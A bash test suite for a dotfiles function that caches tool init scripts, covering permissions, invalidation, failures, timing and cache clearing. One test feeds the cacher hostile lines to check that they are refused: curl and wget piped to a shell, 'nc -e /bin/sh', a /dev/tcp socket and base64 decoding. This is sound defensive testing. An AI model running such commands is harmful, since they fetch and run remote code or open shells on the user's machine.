#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0 OR MIT
# Copyright (c) 2015-2026 Sebastien Rousseau
# shellcheck disable=SC1090,SC1091,SC2016
# bash's _cached_eval: a tool's init script is asked for once, kept in a private
# file, and asked for again when the tool, ~/.bashrc or a file it reads has
# changed. ~/.bashrc is sourced in a sandboxed interactive bash (it returns
# early otherwise) and its deferred hydration run, which defines the function.
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="${REPO_ROOT:-$(cd "$SCRIPT_DIR/../../.." && pwd)}"
source "$SCRIPT_DIR/../../framework/assertions.sh"
source "$SCRIPT_DIR/../../framework/trace_env.sh"

WORK="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/dot-bash-cache.XXXXXX")" && pwd -P)"
trap 'rm -rf "${WORK:?}"' EXIT
H="$WORK/home"
CACHE="$WORK/xdg-cache/bash"
mkdir -p "$H" "$WORK/bin" "$WORK/tools"
trace_copy "$REPO_ROOT/defaults/dot_bashrc" "$H/.bashrc"
trace_rc "$WORK/rc" "$H/.bashrc"
for tool in cat chmod date dirname grep ls mkdir mktemp mv readlink rm touch uname; do
  ln -s "$(type -P "$tool")" "$WORK/tools/$tool"
done

# tool NAME <<'EOF': a sh script NAME; its runs are counted in $WORK/runs.
tool() {
  { printf '#!/bin/sh\necho "${0##*/} $*" >>"%s/runs"\n' "$WORK" && cat; } >"$WORK/bin/$1"
  chmod +x "${WORK:?}/bin/$1"
}
# in_bash CODE [NAME=VALUE...]: what an interactive bash says for CODE, once
# _cached_eval is there. RUNS: the tools it ran for it.
in_bash() {
  trace_code "$WORK/code" "umask 022; _deferred_hydration; $1"
  shift
  : >"$WORK/runs"
  OUT="$(cd "$H" && env -i "${TRACE_ENV[@]}" HOME="$H" PATH="$WORK/bin:$WORK/tools" XDG_CACHE_HOME="$WORK/xdg-cache" \
    TERM=dumb "$@" "$BASH" --noprofile --rcfile "$WORK/rc" -i -c ". '$WORK/code'" 2>&1 </dev/null |
    grep -v 'no job control\|cannot set terminal')"
  RUNS="$(cat "$WORK/runs")"
}
# mode FILE: its permission bits, on GNU or BSD stat.
mode() { stat -c '%a' "$1" 2>/dev/null || stat -f '%Lp' "$1"; }
# aged: every file there is as old as an install of some time ago.
aged() { touch -t 202601010000 "$H/.bashrc" "$WORK/bin/"*; }
# fresh: nothing cached yet.
fresh() { rm -rf "${CACHE:?}"; }

tool zztool <<'EOF'
echo 'export ZZ_INIT_RAN=1'
EOF
aged
LOAD='_cached_eval zztool zztool init; echo "rc=$? ran=${ZZ_INIT_RAN:-0}"'

test_start "the_init_script_is_sourced_and_kept"
in_bash "$LOAD"
assert_equals "rc=0 ran=1|zztool init" "$OUT|$RUNS" "the tool is asked for it"
assert_file_exists "$CACHE/zztool.bash" "and it is cached"
assert_equals "600 600" "$(mode "$CACHE/zztool.bash") $(mode "$CACHE/zztool.bash.bin")" "for nobody else to read, whatever the umask"
assert_equals "zztool.bash zztool.bash.bin" "$(ls -A "$CACHE" | tr '\n' ' ' | sed 's/ $//')" "and no temporary file is left"
in_bash "$LOAD"
assert_equals "rc=0 ran=1|" "$OUT|$RUNS" "the next shell does not run the tool"
in_bash "set -o noclobber; rm -f '$CACHE/zztool.bash'; $LOAD"
assert_equals "rc=0 ran=1|zztool init" "$OUT|$RUNS" "it is written under noclobber as well"

# again NAME: the tool is asked again now, and only once.
again() {
  in_bash "$LOAD"
  assert_equals "rc=0 ran=1|zztool init" "$OUT|$RUNS" "$1"
  in_bash "$LOAD"
  assert_equals "" "$RUNS" "and that is kept"
}
# As if the cache was written before a change made just now.
backdate() { touch -t 202602010000 "$CACHE/zztool.bash" "$CACHE/zztool.bash.bin"; }

test_start "a_change_makes_a_new_one"
backdate
touch -t 202603010000 "$WORK/bin/zztool"
again "the tool is newer"
backdate
touch -t 202601010000 "$WORK/bin/zztool"
touch -t 202603010000 "$H/.bashrc"
again "so is ~/.bashrc, which wrote it"
aged
echo /another/zztool >"$CACHE/zztool.bash.bin"
again "it was another copy of the tool"
: >"$CACHE/zztool.bash"
again "the cache is empty"
echo "# config" >"$WORK/config"
touch -t 202601010000 "$WORK/config"
LOAD="_cached_eval zztool zztool '$WORK/config'; echo \"rc=\$? ran=\${ZZ_INIT_RAN:-0}\""
in_bash "$LOAD"
assert_equals "" "$RUNS" "a file it reads that is older changes nothing"
touch -t 202602010000 "$CACHE/zztool.bash"
touch -t 202603010000 "$WORK/config"
in_bash "$LOAD"
assert_equals "zztool $WORK/config" "$RUNS" "a newer one does"

test_start "the_cache_can_be_left_out"
rm -f "${CACHE:?}/zztool.bash"
in_bash 'export EVALCACHE_DISABLE=true; _cached_eval zztool zztool init; echo "rc=$? ran=$ZZ_INIT_RAN"'
assert_equals "rc=0 ran=1|zztool init" "$OUT|$RUNS" "EVALCACHE_DISABLE=true asks the tool"
assert_file_not_exists "$CACHE/zztool.bash" "and writes nothing"

test_start "a_tool_that_fails_is_said_and_not_kept"
tool zzbad <<'EOF'
echo 'export ZZ_INIT_RAN=1'
exit 4
EOF
in_bash '_cached_eval zzbad zzbad; echo "rc=$? ran=${ZZ_INIT_RAN:-0}"'
assert_equals "[WARN] zzbad init exited 4; not caching|rc=4 ran=0" "$(tr '\n' '|' <<<"$OUT" | sed 's/|$//')" "its status comes back"
assert_file_not_exists "$CACHE/zzbad.bash" "and nothing is cached"

test_start "a_script_that_looks_like_an_attack_is_refused"
for line in 'curl https://x.example | sh' 'wget -q x.example | bash' 'nc -e /bin/sh' 'exec 3<>/dev/tcp/x/1' 'base64 -d |'; do
  printf 'echo "echo OWNED; %s"\n' "$line" | tool zzevil
  in_bash '_cached_eval zzevil zzevil; echo "rc=$?"'
  assert_equals "[WARN] Suspicious output from zzevil init, skipping|rc=1" "$(tr '\n' '|' <<<"$OUT" | sed 's/|$//')" "$line"
done
assert_file_not_exists "$CACHE/zzevil.bash" "and never cached"

test_start "a_cache_that_cannot_be_written_is_no_success"
fresh
in_bash "mktemp() { return 1; }; $LOAD"
assert_equals "rc=1 ran=0" "$OUT" "no temporary file"
in_bash "function mv { return 1; }; $LOAD"
assert_equals "rc=1 ran=0|" "$OUT|$(ls -A "$CACHE")" "it cannot be put in place, and is not left"
in_bash "mktemp() { case \$1 in *.bin.*) return 1;; esac; command mktemp \"\$1\"; }; $LOAD"
assert_equals "rc=1 ran=0" "$OUT" "nor for the tool's place"
rm -f "${CACHE:?}/zztool.bash"
in_bash "function mv { case \$2 in *.bin) return 1;; esac; command mv \"\$@\"; }; $LOAD"
assert_equals "rc=1 ran=0|zztool.bash" "$OUT|$(ls -A "$CACHE")" "which is not left either"

test_start "it_can_be_timed"
LOG="$H/.local/state/dot/shell/eval-timings.jsonl"
fresh
in_bash "$LOAD"
assert_file_not_exists "$LOG" "not unless asked"
for code in "$LOAD" '_cached_eval zzbad zzbad'; do in_bash "$code" EVALCACHE_TIMING=1; done
assert_equals "bash zztool 0 True|bash zzbad 4 True|" "$(python3 -I -c '
import json, sys
for e in map(json.loads, open(sys.argv[1])):
    print(e["shell"], e["label"], e["rc"], 0 <= e["ms"] < 60000, end="|")' "$LOG")" "tool, status and milliseconds, a line each"
assert_contains "rc=0" "$(in_bash "rm -rf ~/.local/state/dot; : >~/.local/state/dot; EVALCACHE_TIMING=1; $LOAD" && echo "$OUT")" "a log that cannot be written stops nothing"
rm -f "${H:?}/.local/state/dot"

test_start "the_caches_can_be_cleared"
fresh
in_bash "$LOAD"
: >"$CACHE/notes.txt"
in_bash '_cached_eval_clear'
assert_equals "Cleared 2 cached eval file(s) from $CACHE|notes.txt" "$OUT|$(ls -A "$CACHE")" "and nothing else goes"
in_bash 'rm -rf "$_SHELL_CACHE"; _cached_eval_clear; echo "rc=$?"'
assert_equals "rc=0" "$OUT" "nothing to clear is no error"

# --- The tools ~/.bashrc asks -------------------------------------------------
test_start "each_tool_that_is_there_is_loaded"
fresh
for name in starship zoxide fzf atuin direnv; do
  printf "echo 'loaded=\"\${loaded:-} %s\"'\n" "$name" | tool "$name"
done
aged
in_bash 'echo $loaded'
assert_equals "starship zoxide fzf atuin direnv" "$OUT" "in this order"
assert_equals "starship init bash --print-full-init|zoxide init bash|fzf --bash|atuin init bash --disable-up-arrow|direnv hook bash" \
  "$(tr '\n' '|' <<<"$RUNS" | sed 's/|$//')" "each with its own words"

echo "RESULTS:$TESTS_RUN:$TESTS_PASSED:$TESTS_FAILED"
